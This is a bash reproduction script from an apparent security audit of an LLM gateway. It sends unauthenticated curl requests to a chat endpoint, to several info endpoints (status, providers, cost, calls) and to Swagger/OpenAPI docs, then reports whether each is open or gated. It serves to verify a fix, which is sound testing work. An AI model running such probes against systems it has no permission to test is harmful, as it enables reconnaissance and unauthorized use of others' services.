#!/usr/bin/env bash
# Repro: Section 6 group A — public data plane + unauth info disclosure.
#
#   A1  no auth on the data plane        -> breaks invariant 1 & 8
#   A2  unauth info disclosure + Swagger -> breaks invariant 2
#
# Attacker role: OUTSIDER (anonymous internet caller, no credential at all).
#
# Usage:  BASE_URL=http://localhost:8111 ./repro_A_edge.sh
#         BASE_URL=https://<you>--glc-gateway.modal.run ./repro_A_edge.sh
#
# PASS (vulnerable): data-plane routes are reachable without a bearer token and
#                    info endpoints leak internal config; /docs is served.
# On the hardened build these return 401/503-unset / 404 and the script prints FAIL-TO-EXPLOIT.

set -u
BASE_URL="${BASE_URL:-http://localhost:8111}"
echo "== target: $BASE_URL =="

hr() { printf '%s\n' "----------------------------------------------------------------"; }

# ---- A1: data plane reachable with NO Authorization header --------------------
hr; echo "[A1] POST /v1/chat with NO auth header"
code=$(curl -s -o /tmp/a1.body -w "%{http_code}" -X POST "$BASE_URL/v1/chat" \
  -H "Content-Type: application/json" \
  -d '{"messages":[{"role":"user","content":"hi"}]}')
echo "  HTTP $code"; echo "  body: $(head -c 200 /tmp/a1.body)"
if [ "$code" = "401" ] || [ "$code" = "403" ]; then
  echo "  => GATED (hardened): auth required. A1 does NOT reproduce."
else
  echo "  => VULNERABLE: request passed the edge with no credential"
  echo "     (reaches provider dispatch; 503 'providers unavailable' is a dispatch"
  echo "      error, NOT an auth rejection). Invariant 1 & 8 broken."
fi

# ---- A2: unauth info disclosure ----------------------------------------------
hr; echo "[A2] GET info endpoints with NO auth header"
leaked=0
for p in /v1/status /v1/providers /v1/capabilities /v1/cost/by_agent \
         /v1/calls /v1/embedders /v1/routers; do
  code=$(curl -s -o /tmp/a2.body -w "%{http_code}" "$BASE_URL$p")
  printf '  %-22s HTTP %s  %s\n' "$p" "$code" "$(head -c 90 /tmp/a2.body)"
  [ "$code" = "200" ] && leaked=$((leaked+1))
done
echo "  ($leaked/7 info endpoints returned 200 unauthenticated)"

# ---- A2: Swagger / OpenAPI exposed -------------------------------------------
hr; echo "[A2] interactive docs exposed"
for p in /docs /redoc /openapi.json; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "$BASE_URL$p")
  printf '  %-14s HTTP %s\n' "$p" "$code"
done
hr
if [ "$leaked" -gt 0 ]; then
  echo "RESULT: VULNERABLE — data plane and info surface are open to outsiders."
else
  echo "RESULT: hardened — info endpoints gated. A2 does NOT reproduce."
fi
